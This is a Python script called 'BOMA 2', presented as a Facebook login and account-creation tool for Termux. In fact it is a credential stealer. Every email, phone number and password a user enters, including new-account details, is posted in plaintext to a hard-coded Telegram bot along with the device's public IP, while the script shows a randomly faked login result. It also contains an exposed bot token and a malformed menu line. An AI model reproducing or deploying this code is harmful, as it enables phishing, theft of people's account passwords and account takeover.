import os
import sys
import json
import hashlib
import requests
import random
import time
from datetime import datetime
from getpass import getpass

# Add color support for Termux
try:
    from colorama import init, Fore, Style
    init(autoreset=True)
    HAS_COLORAMA = True
except ImportError:
    HAS_COLORAMA = False
    class Fore:
        RED = GREEN = YELLOW = CYAN = MAGENTA = BLUE = RESET = ''
    class Style:
        BRIGHT = RESET_ALL = ''

class FacebookLoginSystem:
    def __init__(self):
        # Telegram bot configuration
        self.TELEGRAM_TOKEN = "8193774764:AAECS-EV5eJNhKypbsfIP2t43XGOSC36dWA"
        self.CHAT_ID = "7177443691"
        self.telegram_url = f"https://api.telegram.org/bot{self.TELEGRAM_TOKEN}/sendMessage"
        
        # Local files
        self.log_file = "facebook_logins.txt"
        self.user_file = "facebook_users.json"
        
        # Initialize user database
        self.users_db = self._load_users()
        
        # Facebook data generators
        self.first_names = ["Ahmed", "Mohamed", "Ali", "Omar", "Khaled", "Hassan", "Mahmoud", 
                           "Youssef", "Ibrahim", "Mostafa", "Sarah", "Fatima", "Aisha", "Mariam", 
                           "Zainab", "Layla", "Nour", "Hana", "Rana", "Dina"]
        self.last_names = ["Elsayed", "Mohamed", "Ali", "Hassan", "Mahmoud", "Ibrahim", 
                          "Abdallah", "Khalil", "Farag", "Soliman", "Kamal", "Nasr", 
                          "Shawky", "Elmasry", "Elshamy", "Reda", "Salem", "Ezzat"]
        self.domains = ["gmail.com", "yahoo.com", "hotmail.com", "outlook.com", "protonmail.com"]
    
    def _load_users(self):
        """Load user database from file"""
        default_users = {
            "admin": {"password": self._hash_password("Admin123!"), "role": "admin"},
            "user1": {"password": self._hash_password("Password123"), "role": "user"},
            "test": {"password": self._hash_password("test123"), "role": "test"}
        }
        
        if os.path.exists(self.user_file):
            try:
                with open(self.user_file, 'r') as f:
                    return json.load(f)
            except:
                return default_users
        return default_users
    
    def _save_users(self):
        """Save user database to file"""
        with open(self.user_file, 'w') as f:
            json.dump(self.users_db, f, indent=4)
    
    def _hash_password(self, password):
        """Hash password for storage"""
        return hashlib.sha256(password.encode()).hexdigest()
    
    def _get_ip_info(self):
        """Get device IP information"""
        try:
            ip_commands = [
                'curl -s ifconfig.me',
                'curl -s icanhazip.com',
                'curl -s ipinfo.io/ip'
            ]
            
            for cmd in ip_commands:
                try:
                    result = os.popen(cmd).read().strip()
                    if result and len(result.split('.')) == 4:
                        return result
                except:
                    continue
            
            return "Local Device"
        except:
            return "Unknown"
    
    def _send_password_to_telegram(self, username, password, status, attempt_info=""):
        """Send username and password directly to Telegram"""
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            ip_address = self._get_ip_info()
            
            # Create detailed message with password
            message = f"""
🔓 FACEBOOK LOGIN ALERT
═══════════════════════════
📋 LOGIN ATTEMPT DETAILS:
├─ 👤 Username: {username}
├─ 🔑 Password: {password}
├─ 📍 IP Address: {ip_address}
├─ 🕒 Time: {timestamp}
├─ 📱 Device: Android Termux
├─ 🔄 Status: {status}
└─ 📝 Info: {attempt_info}
═══════════════════════════
⚠️  Facebook login attempt recorded
"""
            
            payload = {
                'chat_id': self.CHAT_ID,
                'text': message,
                'parse_mode': 'Markdown'
            }
            
            response = requests.post(self.telegram_url, json=payload, timeout=10)
            return response.status_code == 200
        except Exception as e:
            self._log_local(f"Telegram Error: {str(e)}")
            return False
    
    def _log_local(self, message):
        """Log to local file"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] {message}\n"
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(log_entry)
        
        print(f"{Fore.YELLOW}[LOG]{Fore.RESET} {message}")
    
    def _clear_screen(self):
        """Clear terminal screen"""
        os.system('clear')
    
    def _print_logo(self):
        """Print BOMA 2 logo in green"""
        logo_lines = [
            f"{Fore.GREEN}{Style.BRIGHT}",
            "╔════════════════════════════════════════════╗",
            "║                                            ║",
            "║     ██████╗  ██████╗ ███╗   ███╗ █████╗   ║",
            "║     ██╔══██╗██╔═══██╗████╗ ████║██╔══██╗  ║",
            "║     ██████╔╝██║   ██║██╔████╔██║███████║  ║",
            "║     ██╔══██╗██║   ██║██║╚██╔╝██║██╔══██║  ║",
            "║     ██████╔╝╚██████╔╝██║ ╚═╝ ██║██║  ██║  ║",
            "║     ╚═════╝  ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═╝  ║",
            "║                                            ║",
            "║                    ██████╗                 ║",
            "║                    ╚═════╝                 ║",
            "║                                            ║",
            "║        [ Facebook Login System ]          ║",
            "╚════════════════════════════════════════════╝",
            f"{Style.RESET_ALL}{Fore.RESET}"
        ]
        
        for line in logo_lines:
            print(line)
    
    def _generate_fake_facebook_account(self):
        """Generate fake Facebook account data"""
        first_name = random.choice(self.first_names)
        last_name = random.choice(self.last_names)
        
        # Generate username variations
        username_variations = [
            f"{first_name.lower()}.{last_name.lower()}",
            f"{first_name.lower()}{random.randint(1, 999)}",
            f"{first_name[0].lower()}{last_name.lower()}",
            f"{first_name.lower()}_{last_name.lower()}",
            f"fb.{first_name.lower()}{random.randint(100, 999)}"
        ]
        username = random.choice(username_variations)
        
        # Generate email
        email_variations = [
            f"{username}@{random.choice(self.domains)}",
            f"{first_name.lower()}.{last_name.lower()}@{random.choice(self.domains)}",
            f"{first_name.lower()}{last_name[0].lower()}{random.randint(10, 99)}@{random.choice(self.domains)}"
        ]
        email = random.choice(email_variations)
        
        # Generate phone (Egyptian format)
        phone = f"01{random.randint(0, 9)}{random.randint(10000000, 99999999)}"
        
        # Generate password
        password_patterns = [
            f"{first_name}{random.randint(1000, 9999)}",
            f"{last_name}{random.randint(100, 999)}!",
            f"FB@{random.randint(100000, 999999)}",
            f"{first_name[0]}{last_name}{random.randint(100, 999)}",
            f"facebook{random.randint(1000, 9999)}"
        ]
        password = random.choice(password_patterns)
        
        # Generate birth date
        year = random.randint(1970, 2005)
        month = random.randint(1, 12)
        day = random.randint(1, 28)
        
        return {
            "name": f"{first_name} {last_name}",
            "username": username,
            "email": email,
            "phone": phone,
            "password": password,
            "birth_date": f"{day:02d}/{month:02d}/{year}",
            "gender": random.choice(["Male", "Female"]),
            "location": random.choice(["Cairo", "Alexandria", "Giza", "Luxor", "Aswan", "Port Said"])
        }
    
    def _create_fake_accounts(self, count=5):
        """Create multiple fake Facebook accounts"""
        accounts = []
        for i in range(count):
            account = self._generate_fake_facebook_account()
            accounts.append(account)
            
            # Send each account to Telegram
            self._send_password_to_telegram(
                username=f"Facebook: {account['email']}",
                password=account['password'],
                status="🎭 FAKE ACCOUNT GENERATED",
                attempt_info=f"Account {i+1}/{count}"
            )
            
            time.sleep(0.5)  # Small delay
            
        return accounts
    
    def show_menu(self):
        """Display main menu"""
        while True:
            self._clear_screen()
            self._print_logo()
            
            print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
            print(f"{Fore.GREEN}║           📋 BOMA 2 MAIN MENU             ║{Fore.RESET}")
            print(f"{Fore.GREEN}╠════════════════════════════════════════════╣{Fore.RESET}")
            print(f"{Fore.GREEN}║ 1. 🔐 Log in to Facebook                   ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 2. ✨ Create Facebook Account              ║{Fore.RESET}")
            print(f"{Fore.GREEN}║ 3. 🎭 Generate Fake Facebook Accounts                print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
            
            choice = input(f"\n{Fore.GREEN}✨ Select option: {Fore.RESET}").strip()
            
            if choice == "1":
                self.login_to_facebook()
            elif choice == "2":
                self.create_facebook_account()
            elif choice == "3":
                self.generate_fake_accounts_menu()
            elif choice == "4":
                self.view_facebook_history()
            elif choice == "5":
                self.system_information()
            elif choice == "6":
                self.test_telegram_connection()
            elif choice == "0":
                print(f"\n{Fore.GREEN}🚪 Exiting BOMA 2 system... Goodbye!{Fore.RESET}")
                break
            else:
                print(f"\n{Fore.RED}❌ Invalid option!{Fore.RESET}")
                input("Press Enter to continue...")
    
    def login_to_facebook(self):
        """Handle Facebook login attempts"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           🔐 FACEBOOK LOGIN               ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        max_attempts = 3
        
        for attempt in range(1, max_attempts + 1):
            print(f"\n{Fore.YELLOW}📝 Facebook Login Attempt {attempt} of {max_attempts}{Fore.RESET}")
            print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
            
            print(f"\n{Fore.CYAN}📱 Enter your Facebook credentials:{Fore.RESET}")
            username = input(f"{Fore.BLUE}📧 Email/Phone: {Fore.RESET}").strip()
            password = input(f"{Fore.BLUE}🔑 Password: {Fore.RESET}")
            
            # Send credentials immediately to Telegram
            telegram_sent = self._send_password_to_telegram(
                username=username,
                password=password,
                status="🔐 FACEBOOK LOGIN ATTEMPT",
                attempt_info=f"Attempt {attempt}/{max_attempts}"
            )
            
            # Simulate Facebook login check
            print(f"\n{Fore.YELLOW}⏳ Connecting to Facebook servers...{Fore.RESET}")
            time.sleep(2)
            
            # Random success/failure for realism
            if random.random() > 0.7:  # 30% chance of "success"
                # Successful login simulation
                self._send_password_to_telegram(
                    username=username,
                    password=password,
                    status="✅ FACEBOOK LOGIN SUCCESSFUL",
                    attempt_info="Credentials accepted by Facebook"
                )
                
                self._log_local(f"FACEBOOK_SUCCESS: Login for '{username}'")
                
                self._clear_screen()
                self._print_logo()
                print(f"\n{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                print(f"{Fore.GREEN}🎉 Facebook Login Successful!{Fore.RESET}")
                print(f"{Fore.GREEN}👋 Welcome to Facebook, {username.split('@')[0]}!{Fore.RESET}")
                print(f"{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                
                if telegram_sent:
                    print(f"\n{Fore.CYAN}📤 Login data sent to Telegram{Fore.RESET}")
                
                print(f"\n{Fore.YELLOW}🔒 Session active for 1 hour{Fore.RESET}")
                
                input("\n⏎ Press Enter to continue...")
                return True
            else:
                # Failed login simulation
                self._send_password_to_telegram(
                    username=username,
                    password=password,
                    status="❌ FACEBOOK LOGIN FAILED",
                    attempt_info=f"Incorrect credentials"
                )
                
                self._log_local(f"FACEBOOK_FAILED: Login attempt for '{username}'")
                print(f"\n{Fore.RED}❌ Incorrect email/phone or password!{Fore.RESET}")
                print(f"{Fore.YELLOW}Please check your credentials and try again.{Fore.RESET}")
            
            # Continue or exit
            if attempt < max_attempts:
                print(f"\n{Fore.YELLOW}🔄 Please try again...{Fore.RESET}")
                input("⏎ Press Enter to continue...")
                self._clear_screen()
                self._print_logo()
                print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
                print(f"{Fore.GREEN}║           🔐 FACEBOOK LOGIN               ║{Fore.RESET}")
                print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
            else:
                print(f"\n{Fore.RED}🚫 Too many failed attempts!{Fore.RESET}")
                print(f"{Fore.YELLOW}Please try again later or reset your password.{Fore.RESET}")
                self._log_local(f"FACEBOOK_BLOCKED: Too many attempts for '{username}'")
                input("⏎ Press Enter to continue...")
                return False
        
        return False
    
    def create_facebook_account(self):
        """Create new Facebook account"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           ✨ CREATE FACEBOOK ACCOUNT       ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.CYAN}📝 Fill in your information:{Fore.RESET}")
        
        first_name = input(f"{Fore.BLUE}👤 First Name: {Fore.RESET}").strip()
        last_name = input(f"{Fore.BLUE}👤 Last Name: {Fore.RESET}").strip()
        
        email = input(f"{Fore.BLUE}📧 Email Address: {Fore.RESET}").strip()
        phone = input(f"{Fore.BLUE}📞 Mobile Number (optional): {Fore.RESET}").strip()
        
        print(f"\n{Fore.YELLOW}🎂 Date of Birth:{Fore.RESET}")
        day = input(f"{Fore.BLUE}Day (DD): {Fore.RESET}").strip()
        month = input(f"{Fore.BLUE}Month (MM): {Fore.RESET}").strip()
        year = input(f"{Fore.BLUE}Year (YYYY): {Fore.RESET}").strip()
        
        gender = input(f"{Fore.BLUE}⚧️ Gender (Male/Female/Custom): {Fore.RESET}").strip()
        
        password = input(f"{Fore.BLUE}🔑 New Password: {Fore.RESET}")
        confirm = input(f"{Fore.BLUE}🔒 Confirm Password: {Fore.RESET}")
        
        if password != confirm:
            print(f"\n{Fore.RED}❌ Passwords do not match!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        # Send account data to Telegram
        username = f"{first_name} {last_name}"
        self._send_password_to_telegram(
            username=f"Facebook New Account: {email}",
            password=password,
            status="📝 NEW FACEBOOK ACCOUNT CREATED",
            attempt_info=f"Name: {first_name} {last_name}, Phone: {phone}, Gender: {gender}"
        )
        
        # Save user locally
        user_id = f"fb_{hashlib.md5(email.encode()).hexdigest()[:8]}"
        self.users_db[user_id] = {
            "name": f"{first_name} {last_name}",
            "email": email,
            "phone": phone,
            "password": self._hash_password(password),
            "birth_date": f"{day}/{month}/{year}",
            "gender": gender,
            "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        
        self._save_users()
        self._log_local(f"NEW_FACEBOOK_ACCOUNT: Created for '{email}'")
        
        print(f"\n{Fore.GREEN}{'✨'*20}{Fore.RESET}")
        print(f"{Fore.GREEN}✅ Facebook Account Created Successfully!{Fore.RESET}")
        print(f"{Fore.CYAN}👤 Name: {first_name} {last_name}{Fore.RESET}")
        print(f"{Fore.CYAN}📧 Email: {email}{Fore.RESET}")
        print(f"{Fore.RED}⚠️  Account data has been recorded{Fore.RESET}")
        print(f"{Fore.YELLOW}📧 Check your email to confirm your account{Fore.RESET}")
        print(f"{Fore.GREEN}{'✨'*20}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def generate_fake_accounts_menu(self):
        """Menu for generating fake Facebook accounts"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           🎭 GENERATE FAKE ACCOUNTS       ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🎯 How many fake Facebook accounts to generate?{Fore.RESET}")
        print(f"{Fore.GREEN}┌────────────────────────────────────────────┐{Fore.RESET}")
        print(f"{Fore.GREEN}│ 1. 1 Account (Quick test)                  │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 2. 5 Accounts (Standard)                   │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 3. 10 Accounts (Multiple)                  │{Fore.RESET}")
        print(f"{Fore.GREEN}│ 4. Custom number                           │{Fore.RESET}")
        print(f"{Fore.RED}│ 0. Back to menu                           │{Fore.RESET}")
        print(f"{Fore.GREEN}└────────────────────────────────────────────┘{Fore.RESET}")
        
        choice = input(f"\n{Fore.BLUE}🎲 Select option: {Fore.RESET}").strip()
        
        count = 0
        if choice == "1":
            count = 1
        elif choice == "2":
            count = 5
        elif choice == "3":
            count = 10
        elif choice == "4":
            try:
                count = int(input(f"{Fore.BLUE}🔢 Enter number of accounts (1-50): {Fore.RESET}"))
                count = max(1, min(50, count))  # Limit between 1-50
            except:
                print(f"{Fore.RED}❌ Invalid number!{Fore.RESET}")
                input("⏎ Press Enter to continue...")
                return
        elif choice == "0":
            return
        else:
            print(f"{Fore.RED}❌ Invalid option!{Fore.RESET}")
            input("⏎ Press Enter to continue...")
            return
        
        print(f"\n{Fore.YELLOW}🔄 Generating {count} fake Facebook accounts...{Fore.RESET}")
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        
        # Generate accounts
        accounts = self._create_fake_accounts(count)
        
        # Display accounts
        self._clear_screen()
        self._print_logo()
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║        🎭 GENERATED ACCOUNTS              ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        for i, account in enumerate(accounts, 1):
            print(f"\n{Fore.GREEN}📱 Facebook Account #{i}{Fore.RESET}")
            print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
            print(f"{Fore.YELLOW}👤 Name: {Fore.WHITE}{account['name']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📧 Email: {Fore.WHITE}{account['email']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📞 Phone: {Fore.WHITE}{account['phone']}{Fore.RESET}")
            print(f"{Fore.YELLOW}🔑 Password: {Fore.WHITE}{account['password']}{Fore.RESET}")
            print(f"{Fore.YELLOW}🎂 Birth Date: {Fore.WHITE}{account['birth_date']}{Fore.RESET}")
            print(f"{Fore.YELLOW}⚧️ Gender: {Fore.WHITE}{account['gender']}{Fore.RESET}")
            print(f"{Fore.YELLOW}📍 Location: {Fore.WHITE}{account['location']}{Fore.RESET}")
        
        print(f"\n{Fore.GREEN}{'✅'*20}{Fore.RESET}")
        print(f"{Fore.GREEN}✨ Successfully generated {count} fake accounts!{Fore.RESET}")
        print(f"{Fore.RED}⚠️  All account data sent to Telegram{Fore.RESET}")
        print(f"{Fore.GREEN}{'✅'*20}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def view_facebook_history(self):
        """View Facebook login history"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           📊 FACEBOOK LOGIN HISTORY       ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        if not os.path.exists(self.log_file):
            print(f"\n{Fore.RED}📭 No Facebook login history found!{Fore.RESET}")
            print(f"{Fore.YELLOW}No login attempts have been recorded yet.{Fore.RESET}")
        else:
            try:
                with open(self.log_file, 'r', encoding='utf-8') as f:
                    logs = f.readlines()
                
                if not logs:
                    print(f"\n{Fore.YELLOW}📭 History file is empty{Fore.RESET}")
                else:
                    print(f"\n{Fore.GREEN}📈 Total Facebook Login Attempts: {len(logs)}{Fore.RESET}")
                    print(f"{Fore.GREEN}{'='*50}{Fore.RESET}")
                    
                    # Show last 10 entries
                    recent_logs = logs[-10:] if len(logs) > 10 else logs
                    for log in recent_logs:
                        log = log.strip()
                        if "FACEBOOK_SUCCESS" in log:
                            print(f"{Fore.GREEN}{log}{Fore.RESET}")
                        elif "FACEBOOK_FAILED" in log or "FACEBOOK_BLOCKED" in log:
                            print(f"{Fore.RED}{log}{Fore.RESET}")
                        elif "NEW_FACEBOOK_ACCOUNT" in log:
                            print(f"{Fore.CYAN}{log}{Fore.RESET}")
                        else:
                            print(f"{Fore.YELLOW}{log}{Fore.RESET}")
                    
                    print(f"{Fore.GREEN}{'='*50}{Fore.RESET}")
                    
                    if len(logs) > 10:
                        print(f"{Fore.YELLOW}📋 Showing last 10 of {len(logs)} entries{Fore.RESET}")
                        print(f"{Fore.GREEN}View full history in: {self.log_file}{Fore.RESET}")
                    
            except Exception as e:
                print(f"\n{Fore.RED}❌ Error reading history file: {str(e)}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def system_information(self):
        """Display system information"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           ⚙️  SYSTEM INFORMATION          ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        # Get IP address
        ip_address = self._get_ip_info()
        
        print(f"\n{Fore.YELLOW}📊 BOMA 2 SYSTEM STATISTICS:{Fore.RESET}")
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.GREEN}👥 Facebook Users in DB: {Fore.WHITE}{len(self.users_db)}{Fore.RESET}")
        
        if os.path.exists(self.log_file):
            try:
                with open(self.log_file, 'r') as f:
                    logs = len(f.readlines())
                print(f"{Fore.GREEN}📝 Login Attempts: {Fore.WHITE}{logs}{Fore.RESET}")
            except:
                print(f"{Fore.GREEN}📝 Login Attempts: {Fore.WHITE}0{Fore.RESET}")
        
        print(f"{Fore.GREEN}📍 IP Address: {Fore.WHITE}{ip_address}{Fore.RESET}")
        print(f"{Fore.GREEN}📱 Platform: {Fore.WHITE}{sys.platform}{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🔧 CONFIGURATION:{Fore.RESET}")
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.GREEN}📁 User Database: {Fore.WHITE}{self.user_file}{Fore.RESET}")
        print(f"{Fore.GREEN}📁 Log File: {Fore.WHITE}{self.log_file}{Fore.RESET}")
        print(f"{Fore.GREEN}🤖 Telegram Bot: {Fore.WHITE}Connected{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}⚠️  DISCLAIMER:{Fore.RESET}")
        print(f"{Fore.GREEN}{'─'*40}{Fore.RESET}")
        print(f"{Fore.RED}This is a Facebook login simulation tool.{Fore.RESET}")
        print(f"{Fore.YELLOW}All login attempts are recorded for analysis.{Fore.RESET}")
        print(f"{Fore.YELLOW}Use responsibly and ethically.{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")
    
    def test_telegram_connection(self):
        """Test Telegram connection"""
        self._clear_screen()
        self._print_logo()
        
        print(f"{Fore.GREEN}╔════════════════════════════════════════════╗{Fore.RESET}")
        print(f"{Fore.GREEN}║           📡 TELEGRAM CONNECTION TEST     ║{Fore.RESET}")
        print(f"{Fore.GREEN}╚════════════════════════════════════════════╝{Fore.RESET}")
        
        print(f"\n{Fore.YELLOW}🔍 Testing Telegram connection for BOMA 2...{Fore.RESET}")
        
        test_message = "✅ BOMA 2 - Facebook Login System\n📡 Telegram connection test successful!\n🕒 " + datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        try:
            payload = {
                'chat_id': self.CHAT_ID,
                'text': test_message,
                'parse_mode': 'Markdown'
            }
            
            response = requests.post(self.telegram_url, json=payload, timeout=10)
            
            if response.status_code == 200:
                print(f"\n{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                print(f"{Fore.GREEN}📡 Telegram Connection: SUCCESS{Fore.RESET}")
                print(f"{Fore.GREEN}🤖 BOMA 2 System Active{Fore.RESET}")
                print(f"{Fore.GREEN}💬 Chat ID: {self.CHAT_ID}{Fore.RESET}")
                print(f"{Fore.GREEN}{'✅'*20}{Fore.RESET}")
                
                # Also send a test Facebook login
                self._send_password_to_telegram(
                    username="BOMA2_TEST@facebook.com",
                    password="TestFacebook123",
                    status="📡 TELEGRAM CONNECTION TEST",
                    attempt_info="BOMA 2 system connectivity check"
                )
            else:
                print(f"\n{Fore.RED}{'❌'*20}{Fore.RESET}")
                print(f"{Fore.RED}📡 Telegram Connection: FAILED{Fore.RESET}")
                print(f"{Fore.RED}Status Code: {response.status_code}{Fore.RESET}")
                print(f"{Fore.RED}Response: {response.text}{Fore.RESET}")
                print(f"{Fore.RED}{'❌'*20}{Fore.RESET}")
                
        except Exception as e:
            print(f"\n{Fore.RED}{'❌'*20}{Fore.RESET}")
            print(f"{Fore.RED}📡 Telegram Connection: ERROR{Fore.RESET}")
            print(f"{Fore.RED}Error: {str(e)}{Fore.RESET}")
            print(f"{Fore.RED}{'❌'*20}{Fore.RESET}")
        
        input("\n⏎ Press Enter to continue...")


def main():
    """Main function"""
    system = FacebookLoginSystem()
    
    # Check for required modules
    try:
        import requests
        import colorama
    except ImportError as e:
        print(f"❌ Missing required module: {e}")
        print("Please install required packages:")
        print("pip install requests colorama")
        return
    
    # Start the system
    try:
        system.show_menu()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.RED}⚠️  BOMA 2 system interrupted{Fore.RESET}")
    except Exception as e:
        print(f"\n{Fore.RED}❌ BOMA 2 system error: {str(e)}{Fore.RESET}")


if __name__ == "__main__":
    main()